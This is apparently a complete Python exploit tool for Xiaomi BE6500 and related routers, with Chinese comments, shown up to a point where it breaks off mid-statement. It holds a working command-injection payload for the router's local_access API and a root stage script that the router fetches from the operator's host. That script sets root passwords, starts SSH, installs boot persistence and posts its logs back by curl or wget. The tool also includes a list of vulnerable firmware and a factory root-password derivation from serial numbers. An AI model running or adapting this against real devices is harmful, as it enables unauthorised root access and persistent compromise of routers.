#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""小米路由器 BE6500（RN02）SSH 开启工具。

适用：小米路由器 BE6500（RN02）/ MiWiFi 稳定版 1.0.64。
原理：利用 device_security/local_access/set_global_enable 的命令注入
      （mac 参数会被整体转大写），让路由器从本机 HTTP 服务取回一段
      stage 脚本并以 root 执行，从而设置 root 密码、启动 dropbear，
      可选安装重启后自启的软固化。

用法：
    python3 be6500_ssh.py                 # 交互式一键开启（默认装固化）
    python3 be6500_ssh.py --check         # 只读检测，不改动路由器
    python3 be6500_ssh.py --stok XXX      # 用已有后台会话，不输密码
    python3 be6500_ssh.py --no-persist    # 只开本次，不装开机自启
    python3 be6500_ssh.py --revert        # 卸载软固化
    python3 be6500_ssh.py --dry-run       # 只打印载荷与 stage，不执行

仅限用于你本人拥有的设备。开启 SSH 会失去官方保修，操作不当有风险。
"""

from __future__ import annotations

import argparse
import getpass
import hashlib
import http.server
import ipaddress
import json
import random
import re
import secrets
import shutil
import socket
import subprocess
import sys
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
from dataclasses import dataclass
from typing import List, Optional, Sequence, Tuple

APP_NAME = "be6500-ssh"
VERSION = "2.0.0"

DEFAULT_IP = "192.168.31.1"
DEFAULT_HTTP_PORT = 80
SSH_PORT = 22

SALT_SN_WITH_SLASH = "6d2df50a-250f-4a30-a5e6-d44fb0960aa0"
SALT_SN_WITHOUT_SLASH = "A2E371B0-B34B-48A5-8C40-A7133F3B5D88"

API_INIT_INFO = "/cgi-bin/luci/api/xqsystem/init_info"
API_LOGIN = "/cgi-bin/luci/api/xqsystem/login"
API_STATUS = "/cgi-bin/luci/;stok={stok}/api/misystem/status"
API_SET_GLOBAL_ENABLE = (
    "/cgi-bin/luci/;stok={stok}/api/device_security/local_access/set_global_enable"
)

USER_AGENT = (
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36"
)

# 经过静态普查确认受影响的 型号/固件 组合（来自 leafnsand/xiaomi-rp01-root）。
KNOWN_VULNERABLE = {
    ("RP01", "1.0.67"),
    ("RP02", "1.0.46"),
    ("RP03", "1.0.63"),
    ("RP04", "1.0.89"),
    ("RP09", "1.0.44"),
    ("RN01", "1.0.74"),
    ("RN02", "1.0.64"),
    ("RN04", "1.0.94"),
    ("RD01", "1.0.52"),
    ("RD02", "1.0.39"),
    ("RD03V2", "2.0.12"),
    ("RD08", "1.1.96"),
}

DEVICE_ID_RE = re.compile(r"var\s+deviceId\s*=\s*'([^']+)'")
LOGIN_KEY_RE = re.compile(r"key\s*:\s*'([0-9a-fA-F]{16,64})'")
ENCRYPT_RE = re.compile(r"newEncryptMode\s*=\s*parseInt\('(\d+)'\)")
TOKEN_RE = re.compile(r'"token"\s*:\s*"([^"]+)"')


class Be6500Error(RuntimeError):
    """本工具的可预期错误。"""


class TransportError(Be6500Error):
    """网络层错误。"""


class ApiError(Be6500Error):
    """路由器接口返回非 0 code。"""

    def __init__(self, code: int, message: str, body: str = ""):
        self.code = code
        self.message = message
        super().__init__(
            f"接口返回 code={code}" + (f"：{message}" if message else "")
        )


class StokError(ApiError):
    def __init__(self, message: str = "STOK 无效或已过期"):
        super().__init__(401, message)


class AuthError(Be6500Error):
    """后台登录失败。"""


@dataclass
class DeviceInfo:
    model: str = ""
    display_name: str = ""
    hardware: str = ""
    rom_version: str = ""
    sn: str = ""
    router_name: str = ""
    encrypt_mode: int = 0
    inited: int = 1

    @classmethod
    def from_payload(cls, payload: dict) -> "DeviceInfo":
        try:
            encrypt_mode = int(payload.get("newEncryptMode") or 0)
        except (TypeError, ValueError):
            encrypt_mode = 0
        try:
            inited = int(payload.get("inited") or 0)
        except (TypeError, ValueError):
            inited = 0
        return cls(
            model=str(payload.get("model") or ""),
            display_name=str(payload.get("displayName") or ""),
            hardware=str(payload.get("hardware") or ""),
            rom_version=str(payload.get("romversion") or ""),
            sn=str(payload.get("id") or ""),
            router_name=str(payload.get("routername") or ""),
            encrypt_mode=encrypt_mode,
            inited=inited,
        )

    def describe(self) -> str:
        name = self.display_name or self.model or "未知型号"
        meta = " / ".join(x for x in (self.hardware, self.rom_version) if x)
        return name + (f"（{meta}）" if meta else "")

    def is_known_vulnerable(self) -> bool:
        return (self.hardware.upper(), self.rom_version) in KNOWN_VULNERABLE

    def is_be6500(self) -> bool:
        return self.hardware.upper() == "RN02" or "rn02" in self.model.lower()


# --------------------------------------------------------------------------
# 密码
# --------------------------------------------------------------------------


def calc_password(sn: str, salt: Optional[str] = None) -> str:
    """md5(SN + salt) 的前 8 位，即小米出厂 root 密码。"""
    sn = sn.strip()
    if not sn:
        raise Be6500Error("SN 不能为空")
    if salt is None:
        salt = SALT_SN_WITH_SLASH if "/" in sn else SALT_SN_WITHOUT_SLASH
    return hashlib.md5((sn + salt).encode("utf-8")).hexdigest()[:8]


def password_candidates(sn: str) -> List[Tuple[str, str]]:
    sn = sn.strip()
    out: List[Tuple[str, str]] = []
    if "/" in sn:
        out.append(("标准（SN 含 /，新盐）", calc_password(sn, SALT_SN_WITH_SLASH)))
        out.append(("备用（旧盐）", calc_password(sn, SALT_SN_WITHOUT_SLASH)))
    else:
        out.append(("标准（旧式 SN，旧盐）", calc_password(sn, SALT_SN_WITHOUT_SLASH)))
        out.append(("备用（新盐）", calc_password(sn, SALT_SN_WITH_SLASH)))
    if sn.lower() != sn:
        salt = SALT_SN_WITH_SLASH if "/" in sn else SALT_SN_WITHOUT_SLASH
        out.append(("大写 SN", calc_password(sn.upper(), salt)))
    seen = set()
    uniq = []
    for label, value in out:
        if value not in seen:
            seen.add(value)
            uniq.append((label, value))
    return uniq


def hash_login_password(password: str, key: str, nonce: str,
                        encrypt_mode: int) -> str:
    """复刻后台登录：sha256(nonce + sha256(pwd+key)) 或 sha1 版本。"""
    algo = hashlib.sha256 if encrypt_mode == 1 else hashlib.sha1
    inner = algo((password + key).encode("utf-8")).hexdigest()
    return algo((nonce + inner).encode("utf-8")).hexdigest()


# --------------------------------------------------------------------------
# HTTP
# --------------------------------------------------------------------------


def http_base(ip: str, port: int = DEFAULT_HTTP_PORT) -> str:
    return f"http://{ip}" if port == DEFAULT_HTTP_PORT else f"http://{ip}:{port}"


def parse_api_response(raw: bytes) -> Tuple[Optional[int], str]:
    text = raw.decode("utf-8", "replace").strip()
    if not text:
        return None, ""
    if text[:1] in "{[":
        try:
            obj = json.loads(text)
        except ValueError:
            obj = None
        if isinstance(obj, dict) and "code" in obj:
            try:
                code = int(obj["code"])
            except (TypeError, ValueError):
                code = None
            if code is not None:
                return code, str(obj.get("msg") or obj.get("message") or "")
    match = re.search(r'"code"\s*:\s*(-?\d+)', text)
    if match:
        return int(match.group(1)), ""
    return None, text[:160]


class MiwifiClient:
    """小米后台 HTTP 客户端（直连，不走系统代理）。"""

    def __init__(self, ip: str, *, http_port: int = DEFAULT_HTTP_PORT,
                 timeout: float = 10.0):
        self.ip = ip
        self.http_port = http_port
        self.timeout = timeout
        self.base_url = http_base(ip, http_port)
        self._opener = urllib.request.build_opener(
            urllib.request.ProxyHandler({})
        )

    def _fetch(self, path: str, *, data: Optional[bytes] = None,
               timeout: Optional[float] = None) -> Tuple[int, bytes]:
        url = self.base_url + path
        headers = {
            "User-Agent": USER_AGENT,
            "Accept": "application/json, text/plain, */*",
            "Accept-Language": "zh-CN,zh;q=0.9",
            "Referer": self.base_url + "/cgi-bin/luci/web",
            "Origin": self.base_url,
        }
        if data is not None:
            headers["Content-Type"] = (
                "application/x-www-form-urlencoded; charset=UTF-8"
            )
        request = urllib.request.Request(
            url, data=data, headers=headers, method="POST" if data is not None else "GET"
        )
        try:
            with self._opener.open(request, timeout=timeout or self.timeout) as response:
                return response.getcode(), response.read()
        except urllib.error.HTTPError as exc:
            return exc.code, exc.read()
        except (urllib.error.URLError, OSError) as exc:
            reason = getattr(exc, "reason", exc)
            raise TransportError(f"无法连接 {url}：{reason}") from exc

    def fetch_text(self, path: str, *, data: Optional[bytes] = None,
                   timeout: Optional[float] = None) -> str:
        status, raw = self._fetch(path, data=data, timeout=timeout)
        if status >= 400 and not raw:
            raise Be6500Error(f"{path} 返回 HTTP {status}")
        return raw.decode("utf-8", "replace")

    def fetch_json(self, path: str, *, timeout: Optional[float] = None) -> dict:
        status, raw = self._fetch(path, timeout=timeout)
        if status >= 400:
            raise Be6500Error(f"{path} 返回 HTTP {status}")
        try:
            payload = json.loads(raw.decode("utf-8", "replace"))
        except ValueError as exc:
            raise Be6500Error(f"{path} 返回的不是 JSON") from exc
        if not isinstance(payload, dict):
            raise Be6500Error(f"{path} 返回格式异常")
        return payload

    def init_info(self, timeout: Optional[float] = None) -> DeviceInfo:
        payload = self.fetch_json(API_INIT_INFO, timeout=timeout)
        if int(payload.get("code", -1)) != 0:
            raise Be6500Error(f"init_info 返回异常：{str(payload)[:160]}")
        return DeviceInfo.from_payload(payload)

    def login(self, password: str) -> str:
        """用后台密码登录并返回 stok。失败只尝试一次，避免触发后台锁定。"""
        page = self.fetch_text("/cgi-bin/luci/web")
        device_match = DEVICE_ID_RE.search(page)
        key_match = LOGIN_KEY_RE.search(page)
        if not (device_match and key_match):
            raise AuthError(
                "登录页缺少 deviceId/key，无法自动登录；"
                "请在浏览器登录后改用 --stok 提供会话令牌。"
            )
        device_id = device_match.group(1)
        key = key_match.group(1)
        mode = 0
        mode_match = ENCRYPT_RE.search(page)
        if mode_match:
            mode = int(mode_match.group(1))

        nonce = "0_{}_{}_{}".format(
            device_id, int(time.time()), random.randrange(0, 10000)
        )
        password_hash = hash_login_password(password, key, nonce, mode)
        body = urllib.parse.urlencode(
            {
                "username": "admin",
                "password": password_hash,
                "logtype": "2",
                "nonce": nonce,
            }
        ).encode("utf-8")
        text = self.fetch_text(API_LOGIN, data=body, timeout=self.timeout)
        code, message = parse_api_response(text.encode("utf-8"))
        if code != 0:
            raise AuthError(
                "后台登录失败"
                + (f"（code={code} {message}）" if code is not None else "")
                + "。请确认密码；多次失败后台会暂时禁止登录，"
                "也可在浏览器登录后用 --stok 传令牌。"
            )
        token_match = TOKEN_RE.search(text)
        if not token_match:
            raise AuthError(f"登录响应中没有 token：{text[:160]}")
        return token_match.group(1)

    def inject(self, payload: str, stok: str, *, timeout: float = 60.0) -> str:
        """把 uppercase-safe 载荷送进 set_global_enable。

        注意：路由器会在 os.execute 中同步执行 stage，HTTP 响应可能
        比 stage 的回连更晚，所以这里给足超时。
        """
        path = API_SET_GLOBAL_ENABLE.format(stok=stok)
        body = (
            "mac=" + urllib.parse.quote(payload, safe="") + "&enable=1"
        ).encode("utf-8")
        status, raw = self._fetch(path, data=body, timeout=timeout)
        text = raw.decode("utf-8", "replace")
        code, message = parse_api_response(raw)
        if status in (401, 403) or code == 401:
            raise StokError("STOK 无效或已过期")
        if status >= 500:
            # 网关超时不代表命令没执行：stage 可能已经在跑，交给调用方继续等回连。
            raise TransportError(f"路由器后台返回 HTTP {status}，命令可能已执行")
        if code is None:
            if "login" in text.lower() or "stok" in text.lower():
                raise StokError("STOK 已失效，请重新登录后台")
            raise ApiError(-1, "无法解析注入接口响应", text[:200])
        if code != 0:
            raise ApiError(code, message, text[:200])
        return text

    def stok_valid(self, stok: str) -> Optional[bool]:
        """True=有效，False=明确无效，None=无法判断（接口不存在等）。"""
        try:
            status, raw = self._fetch(API_STATUS.format(stok=stok))
        except TransportError:
            return None
        code, _ = parse_api_response(raw)
        if status in (401, 403) or code == 401:
            return False
        if code is None:
            return None
        return code == 0


# --------------------------------------------------------------------------
# stage / payload
# --------------------------------------------------------------------------


def sh_quote(value: str) -> str:
    """POSIX shell 单引号转义。"""
    return "'" + value.replace("'", "'\"'\"'") + "'"


def build_payload(lhost: str, stage_port: int, token: str) -> str:
    """生成 mac 参数里的载荷（整串必须不含小写字母）。"""
    lines = [
        "x' #",
        "A=${PATH#*:}",
        "C=${A%%:*}",
        (
            f"$C/???? HTTP://{lhost}:{stage_port}/S/{token}"
            "| . /[!0-9][!0-9][!0-9][!0-9]"
            "/[!0-9][!0-9][!0-9][!0-9]/??/0 #"
        ),
    ]
    # 第一行的 "x" 会被路由器转成 "X"，但它只是引号前的填充字符，无影响。
    if token.upper() != token:
        raise Be6500Error("内部错误：stage token 必须为大写")
    if not re.fullmatch(r"\d+\.\d+\.\d+\.\d+", lhost):
        raise Be6500Error(f"lhost 必须是 IPv4 地址：{lhost}")
    return "\n".join(lines)


STAGE_BODY = r"""#!/bin/sh
LOG=/tmp/be6500_ssh_stage.log
{
  echo "=== device ==="
  id
  cat /etc/openwrt_release 2>/dev/null | head -n 3
  echo "=== enable ssh ==="
  nvram set ssh_en=1
  nvram commit
  echo "SSH_EN=$(nvram get ssh_en)"
  echo "=== root password ==="
  printf '%s\n%s\n' @@PASSWORD@@ @@PASSWORD@@ | passwd root
  echo "PASSWD_RC=$?"
  echo "=== host key ==="
  mkdir -p /etc/dropbear
  if [ ! -s /etc/dropbear/dropbear_rsa_host_key ]; then
    rm -f /etc/dropbear/dropbear_rsa_host_key
    dropbearkey -t rsa -f /etc/dropbear/dropbear_rsa_host_key 2>&1 ||
      /usr/bin/dropbearkey -t rsa -f /etc/dropbear/dropbear_rsa_host_key 2>&1 ||
      /usr/sbin/dropbearkey -t rsa -f /etc/dropbear/dropbear_rsa_host_key 2>&1
  fi
  echo "HOSTKEY_SIZE=$(wc -c < /etc/dropbear/dropbear_rsa_host_key 2>/dev/null)"
  echo "=== start dropbear ==="
  sed -i 's/channel=.*/channel="debug"/g' /etc/init.d/dropbear 2>&1
  /etc/init.d/dropbear enable 2>&1
  /etc/init.d/dropbear restart 2>&1
  # init 脚本可能因 release 通道直接 return 0，这里再兜底直接拉起
  pidof dropbear >/dev/null 2>&1 ||
    /usr/sbin/dropbear -p 22 2>&1 ||
    /usr/sbin/dropbear -R -p 22 2>&1
@@PERSIST@@
  echo "=== verify ==="
  ps w 2>/dev/null | grep -i dropbear | grep -v grep
  netstat -lnp 2>/dev/null | grep ':22'
  echo "=== done ==="
} > "$LOG" 2>&1
curl -s -m 8 --data-binary @"$LOG" @@CALLBACK@@ >/dev/null 2>&1 ||
  wget -q -O /dev/null --post-file="$LOG" @@CALLBACK@@ >/dev/null 2>&1
"""

PERSIST_BLOCK = r"""  echo "=== install persistence ==="
  mkdir -p /data/auto_ssh/keys
  sleep 2
  for f in /etc/dropbear/*; do
    [ -s "$f" ] && cp -f "$f" /data/auto_ssh/keys/
  done
  chmod 600 /data/auto_ssh/keys/* 2>/dev/null
  cat > /data/auto_ssh/auto_ssh.sh <<'PERSIST_EOF'
#!/bin/sh
# 开机自启：恢复 host key，绕过 release 通道检查，拉起 dropbear。
if pidof dropbear >/dev/null 2>&1; then exit 0; fi
sleep 5
mkdir -p /etc/dropbear
for f in /data/auto_ssh/keys/*; do
  [ -s "$f" ] && cp -f "$f" /etc/dropbear/
done
chmod 600 /etc/dropbear/* 2>/dev/null
sed -i 's/channel=.*/channel="debug"/g' /etc/init.d/dropbear 2>/dev/null
nvram set ssh_en=1
/etc/init.d/dropbear enable
/etc/init.d/dropbear restart
PERSIST_EOF
  chmod 755 /data/auto_ssh/auto_ssh.sh
  sh -n /data/auto_ssh/auto_ssh.sh && echo "CHECK_PERSIST_SYNTAX=OK" || echo "CHECK_PERSIST_SYNTAX=FAIL"
  uci set firewall.auto_ssh=include
  uci set firewall.auto_ssh.type='script'
  uci set firewall.auto_ssh.path='/data/auto_ssh/auto_ssh.sh'
  uci set firewall.auto_ssh.enabled='1'
  uci commit firewall
  echo "CHECK_PERSIST=OK"
"""

PERSIST_SKIP = '  echo "CHECK_PERSIST=SKIPPED"\n'

REVERT_BODY = r"""  echo "=== remove firewall include ==="
  uci delete firewall.auto_ssh 2>&1
  uci commit firewall
  echo "=== remove /data/auto_ssh ==="
  rm -rf /data/auto_ssh
  echo "=== verify ==="
  uci get firewall.auto_ssh 2>&1
  ls -ld /data/auto_ssh 2>&1
  echo "=== done ==="
"""


def build_stage(password: str, callback_url: str, persist: bool) -> str:
    if "\n" in password or "\r" in password or "\x00" in password:
        raise Be6500Error("SSH 密码不能包含换行符")
    stage = STAGE_BODY.replace("@@PASSWORD@@", sh_quote(password))
    stage = stage.replace("@@CALLBACK@@", callback_url)
    stage = stage.replace("@@PERSIST@@", PERSIST_BLOCK if persist else PERSIST_SKIP)
    if "@@" in stage:
        raise Be6500Error("内部错误：stage 模板占位符未替换")
    return stage


def build_revert_stage(callback_url: str) -> str:
    body = ("#!/bin/sh\n"
            "LOG=/tmp/be6500_ssh_revert.log\n"
            "{\n" + REVERT_BODY + "} > \"$LOG\" 2>&1\n"
            "curl -s -m 8 --data-binary @\"$LOG\" " + callback_url + " >/dev/null 2>&1 ||\n"
            "  wget -q -O /dev/null --post-file=\"$LOG\" " + callback_url + " >/dev/null 2>&1\n")
    return body


# --------------------------------------------------------------------------
# 本机 HTTP stage 服务
# --------------------------------------------------------------------------


class StageServer:
    """只向路由器 IP 提供 stage，并接收 stage 回传的日志。"""

    def __init__(self, router_ip: str, token: str, stage_body: str,
                 port: int = 0):
        self.router_ip = router_ip
        self.token = token
        self.stage_bytes = stage_body.encode("utf-8")
        self.log_body: Optional[bytes] = None
        self.log_event = threading.Event()
        outer = self

        class Handler(http.server.BaseHTTPRequestHandler):
            protocol_version = "HTTP/1.1"

            def log_message(self, *args):
                pass

            def handle_error(self, request, client_address):
                pass

            def _allowed(self) -> bool:
                return self.client_address[0] == outer.router_ip

            def _send(self, status: int, body: bytes = b"") -> None:
                self.send_response(status)
                self.send_header("Content-Type", "text/plain; charset=utf-8")
                self.send_header("Content-Length", str(len(body)))
                self.send_header("Cache-Control", "no-store")
                self.end_headers()
                self.wfile.write(body)

            def do_GET(self):
                if self._allowed() and self.path == f"/S/{outer.token}":
                    self._send(200, outer.stage_bytes)
                else:
                    self._send(404, b"not found")

            def do_POST(self):
                length = int(self.headers.get("Content-Length") or 0)
                body = self.rfile.read(length) if length else b""
                if self._allowed() and self.path == f"/log/{outer.token}":
                    outer.log_body = body
                    outer.log_event.set()
                    self._send(200, b"ok")
                else:
                    self._send(404, b"not found")

        self.httpd = http.server.ThreadingHTTPServer(("0.0.0.0", port), Handler)
        self.httpd.daemon_threads = True
        self.port = self.httpd.server_address[1]
        self._thread: Optional[threading.Thread] = None
        self._started = False

    def start(self) -> None:
        if self._started:
            return
        self._started = True
        self._thread = threading.Thread(target=self.httpd.serve_forever, daemon=True)
        self._thread.start()

    def stop(self) -> None:
        try:
            if self._started:
                self._started = False
                self.httpd.shutdown()
        finally:
            try:
                self.httpd.server_close()
            except OSError:
                pass


# --------------------------------------------------------------------------
# 网络工具
# --------------------------------------------------------------------------


def parse_gateway(text: str) -> Optional[str]:
    match = re.search(r"^\s*gateway:\s*(\d+\.\d+\.\d+\.\d+)", text, re.MULTILINE)
    if match:
        return match.group(1)
    match = re.search(r"\bvia\s+(\d+\.\d+\.\d+\.\d+)", text)
    return match.group(1) if match else None


def detect_gateway() -> Optional[str]:
    for argv in (["route", "-n", "get", "default"], ["ip", "route", "show", "default"]):
        executable = shutil.which(argv[0])
        if not executable:
            continue
        try:
            result = subprocess.run(
                [executable] + argv[1:], capture_output=True, text=True, timeout=5
            )
        except (OSError, subprocess.TimeoutExpired):
            continue
        gateway = parse_gateway(result.stdout)
        if gateway:
            return gateway
    return None


def detect_lhost(router_ip: str) -> str:
    """本机去往路由器所走网卡的 IP，也就是路由器能回连的地址。"""
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        sock.connect((router_ip, 80))
        return sock.getsockname()[0]
    except OSError:
        return "127.0.0.1"
    finally:
        sock.close()


def tcp_port_open(ip: str, port: int, timeout: float = 2.0) -> bool:
    try:
        with socket.create_connection((ip, port), timeout=timeout):
            return True
    except OSError:
        return False


def port_banner(ip: str, port: int = SSH_PORT, timeout: float = 2.0) -> Optional[str]:
    try:
        with socket.create_connection((ip, port), timeout=timeout) as sock:
            sock.settimeout(timeout)
            data = sock.recv(128)
    except OSError:
        return None
    text = data.decode("utf-8", "replace").strip()
    return text.splitlines()[0] if text else None


# --------------------------------------------------------------------------
# CLI
# --------------------------------------------------------------------------


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        prog="be6500_ssh.py",
        description="小米路由器 BE6500（RN02）SSH 开启工具",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=(
            "示例：\n"
            "  python3 be6500_ssh.py --check\n"
            "  python3 be6500_ssh.py                      # 交互式，默认装开机自启\n"
            "  python3 be6500_ssh.py --stok 1a2b... --yes\n"
            "  python3 be6500_ssh.py --no-persist\n"
            "  python3 be6500_ssh.py --revert\n"
            "  python3 be6500_ssh.py --dry-run\n"
        ),
    )
    parser.add_argument("--ip", help="路由器地址（默认自动取默认网关）")
    parser.add_argument("--http-port", type=int, default=DEFAULT_HTTP_PORT,
                        help="路由器后台端口（默认 80）")
    parser.add_argument("--stok", help="后台 URL 中 stok= 的值；提供后不再登录")
    parser.add_argument("--password", help="路由器后台管理密码（仅用于换取 stok）")
    parser.add_argument("--ssh-password",
                        help="设置给 root 的 SSH 密码（默认按 SN 计算）")
    parser.add_argument("--sn", help="设备 SN（默认自动读取）")
    parser.add_argument("--lhost", help="本机在局域网中的 IP（默认自动检测）")
    parser.add_argument("--stage-port", type=int, default=0,
                        help="本机 stage 服务端口（默认自动选择）")
    parser.add_argument("--wait", type=float, default=30.0,
                        help="等待 stage 回连 / SSH 起来的最长秒数（默认 30）")
    parser.add_argument("--timeout", type=float, default=10.0,
                        help="HTTP 超时秒数（默认 10）")
    parser.add_argument("--check", action="store_true",
                        help="只读检测：型号、固件、SN、22 端口、STOK")
    parser.add_argument("--password-only", action="store_true",
                        help="只按 SN 计算 root 密码，不联网")
    parser.add_argument("--revert", action="store_true",
                        help="卸载开机自启（保留当前 SSH 会话）")
    parser.add_argument("--no-persist", action="store_true",
                        help="不安装开机自启（默认会安装）")
    parser.add_argument("--force", action="store_true",
                        help="22 端口已开时仍重新执行")
    parser.add_argument("--no-verify", action="store_true",
                        help="不检查 22 端口，只依赖 stage 回连")
    parser.add_argument("--dry-run", action="store_true",
                        help="只打印载荷和 stage，不发送到路由器")
    parser.add_argument("--yes", "-y", action="store_true", help="跳过确认")
    parser.add_argument("--version", action="version",
                        version=f"{APP_NAME} {VERSION}")
    return parser


def ask(prompt: str) -> str:
    if not sys.stdin.isatty():
        raise Be6500Error("当前不是交互终端，请使用参数提供所需信息")
    try:
        return input(prompt).strip()
    except EOFError as exc:
        raise Be6500Error("没有读到输入") from exc


def ask_password() -> str:
    if not sys.stdin.isatty():
        raise Be6500Error("当前不是交互终端，请用 --password 或 --stok")
    try:
        return getpass.getpass("路由器后台管理密码（不回显）: ")
    except (EOFError, KeyboardInterrupt) as exc:
        raise Be6500Error("已取消输入") from exc


def confirm(prompt: str, assume_yes: bool) -> bool:
    if assume_yes:
        return True
    if not sys.stdin.isatty():
        raise Be6500Error("非交互模式下请加 --yes 确认")
    return input(f"{prompt} [y/N]: ").strip().lower() in ("y", "yes")


def extract_stok(value: str) -> str:
    value = (value or "").strip()
    match = re.search(r"stok=([A-Za-z0-9]+)", value)
    if match:
        value = match.group(1)
    value = value.strip().strip("/")
    if not re.fullmatch(r"[A-Za-z0-9]{8,64}", value):
        raise Be6500Error(
            "STOK 格式不正确：应为 8-64 位字母数字（可粘贴完整后台 URL）"
        )
    return value


def resolve_ip(args: argparse.Namespace) -> str:
    if args.ip:
        try:
            return str(ipaddress.IPv4Address(args.ip.strip()))
        except ipaddress.AddressValueError as exc:
            raise Be6500Error(f"IP 地址不合法：{args.ip}") from exc
    gateway = detect_gateway()
    if gateway:
        print(f"[i] 默认网关：{gateway}")
        return gateway
    print(f"[i] 未检测到默认网关，使用 {DEFAULT_IP}")
    return DEFAULT_IP


def print_device(device: DeviceInfo) -> None:
    print(f"[i] 设备：{device.describe()}")
    if device.router_name:
        print(f"[i] 名称：{device.router_name}")
    print(f"[i] 序列号：{device.sn or '未知'}")
    if device.is_known_vulnerable():
        extra = "，RN02 / 1.0.64 已实测" if (
            device.is_be6500() and device.rom_version == "1.0.64"
        ) else ""
        print(f"[i] 固件在已知可注入列表中{extra}")
    else:
        print("[!] 该型号/固件不在已验证列表，注入可能不生效")


def print_credentials(ip: str, password: str, persist: bool) -> None:
    print()
    print("SSH 登录信息")
    print("  用户：root")
    print(f"  密码：{password}")
    print(f"  命令：ssh -o HostKeyAlgorithms=+ssh-rsa root@{ip}")
    if persist:
        print("  已安装开机自启：/data/auto_ssh/auto_ssh.sh + firewall include")
    else:
        print("  提示：未安装开机自启，路由器重启后 SSH 会失效")
    print("  建议登录后执行 passwd root 修改密码。")


def summarize_stage_log(text: str) -> List[str]:
    checks = []
    if "SSH_EN=1" in text:
        checks.append("ssh_en=1")
    if "CHECK_PERSIST=OK" in text:
        checks.append("开机自启已写入")
    if "PASSWD_RC=0" in text:
        checks.append("root 密码已设置")
    if "HOSTKEY_SIZE=" in text:
        match = re.search(r"HOSTKEY_SIZE=(\d+)", text)
        if match and int(match.group(1)) > 0:
            checks.append(f"host key {match.group(1)} 字节")
    if re.search(r":22\b", text):
        checks.append("22 端口有监听记录")
    return checks


def wait_for_success(server: StageServer, ip: str, wait_seconds: float,
                     *, no_verify: bool) -> Tuple[bool, bool, Optional[str]]:
    """返回 (callback, banner, banner_text)。"""
    deadline = time.time() + max(wait_seconds, 1.0)
    banner: Optional[str] = None
    while time.time() < deadline:
        if not no_verify:
            banner = port_banner(ip)
            if banner:
                break
        if server.log_event.is_set():
            if no_verify:
                break
            # 回连已到，端口还没起：继续等端口（最多到 deadline）
        time.sleep(0.4)
    if not no_verify and not banner:
        banner = port_banner(ip)
    return server.log_event.is_set(), bool(banner), banner


def wait_for_callback(server: StageServer, wait_seconds: float) -> bool:
    deadline = time.time() + max(wait_seconds, 1.0)
    while time.time() < deadline and not server.log_event.is_set():
        time.sleep(0.3)
    return server.log_event.is_set()


def _print_stage_log(raw: bytes) -> None:
    text = raw.decode("utf-8", "replace").strip()
    if not text:
        print("[!] stage 回连内容为空")
        return
    print("\n----- 路由器执行日志 -----")
    for line in text.splitlines():
        print("  " + line)
    print("----- 日志结束 -----")


def _login(args: argparse.Namespace, client: MiwifiClient) -> str:
    password = args.password
    if password is None:
        print(
            "[i] 需要后台管理密码来换一次会话令牌（只用于计算登录哈希，不会保存）。\n"
            "    不想输入密码时，可先在浏览器登录，再用 --stok 传令牌。"
        )
        password = ask_password()
    print("  · 登录后台 ... ", end="", flush=True)
    token = client.login(password)
    print("成功")
    return token




def _run_unlock(args: argparse.Namespace, client: MiwifiClient,
                device: Optional[DeviceInfo], ip: str, stok: Optional[str]) -> int:
    sn = (args.sn or (device.sn if device else "")).strip()
    if not sn:
        sn = ask("设备 SN（路由器底部，如 12345/ABCDE6789）：")
    if not sn:
        raise Be6500Error("SN 不能为空")

    password = args.ssh_password or calc_password(sn)
    persist = not args.no_persist
    lhost = args.lhost or detect_lhost(ip)
    try:
        ipaddress.IPv4Address(lhost)
    except ipaddress.AddressValueError as exc:
        raise Be6500Error(f"--lhost 不是合法 IPv4：{lhost}") from exc
    if lhost.startswith("127.") and not ip.startswith("127."):
        raise Be6500Error(
            "无法确定本机在局域网中的 IP；请用 --lhost 指定（如 192.168.31.100）"
        )

    # 已经开着就不用再注入（--force 可用于补装持久化）
    baseline_open = tcp_port_open(ip, SSH_PORT)
    if baseline_open and not args.force and not args.dry_run:
        print(f"[i] SSH {SSH_PORT} 端口已在监听，无需重复开启。")
        print_credentials(ip, password, persist=False)
        candidates = password_candidates(sn)
        if len(candidates) > 1:
            print(f"如密码不对，可尝试备用密码：{candidates[1][1]}")
        print("本次未改动路由器；如需安装开机自启，可加 --force 重新执行。")
        return 0

    stok = extract_stok(stok) if stok else None
    token = secrets.token_hex(8).upper()
    try:
        stage_server = StageServer(ip, token, "", port=args.stage_port)
    except OSError as exc:
        raise Be6500Error(
            f"无法监听 stage 端口 {args.stage_port}：{exc}；可用 --stage-port 换一个"
        ) from exc
    callback_url = f"http://{lhost}:{stage_server.port}/log/{token}"
    stage = build_stage(password, callback_url, persist)
    payload = build_payload(lhost, stage_server.port, token)
    stage_server.stage_bytes = stage.encode("utf-8")

    print()
    print("执行计划：")
    print(f"  · 本机 stage 服务：{lhost}:{stage_server.port}（只接受 {ip}）")
    print("  · 注入 set_global_enable，让路由器取回并执行 stage")
    print("  · 设置 root 密码并启动 dropbear")
    print("  · " + ("安装开机自启（/data/auto_ssh + firewall include）" if persist
                   else "不安装开机自启，仅本次有效"))
    print("  · 该接口会提交 parentalctl 配置，后台可能短暂卡顿或断网几秒")
    print()

    if args.dry_run:
        print("----- mac 载荷（原始） -----")
        print(payload)
        print("----- mac 载荷（URL 编码后） -----")
        print("mac=" + urllib.parse.quote(payload, safe="") + "&enable=1")
        print("----- stage 脚本 -----")
        print(stage)
        print("----- DRY-RUN 结束：未向路由器发送任何请求 -----")
        stage_server.stop()
        return 0

    try:
        if not confirm("确认继续？", args.yes):
            print("已取消。")
            return 1

        if not stok:
            stok = _login(args, client)
        assert stok
        if args.stok:
            valid = client.stok_valid(stok)
            if valid is False:
                raise StokError("STOK 无效或已过期，请重新登录后台获取")

        stage_server.start()
        print("  · 注入载荷 ... ", end="", flush=True)
        inject_error: Optional[Be6500Error] = None
        try:
            client.inject(payload, stok, timeout=max(args.wait + 30.0, 60.0))
            print("已接受（code=0；是否真正执行以回连为准）")
        except TransportError as exc:
            inject_error = exc
            print("无响应（stage 可能仍在执行，继续等待回连）")

        print(f"  · 等待 stage 回连 / SSH 起来（最多 {args.wait:.0f} 秒） ... ",
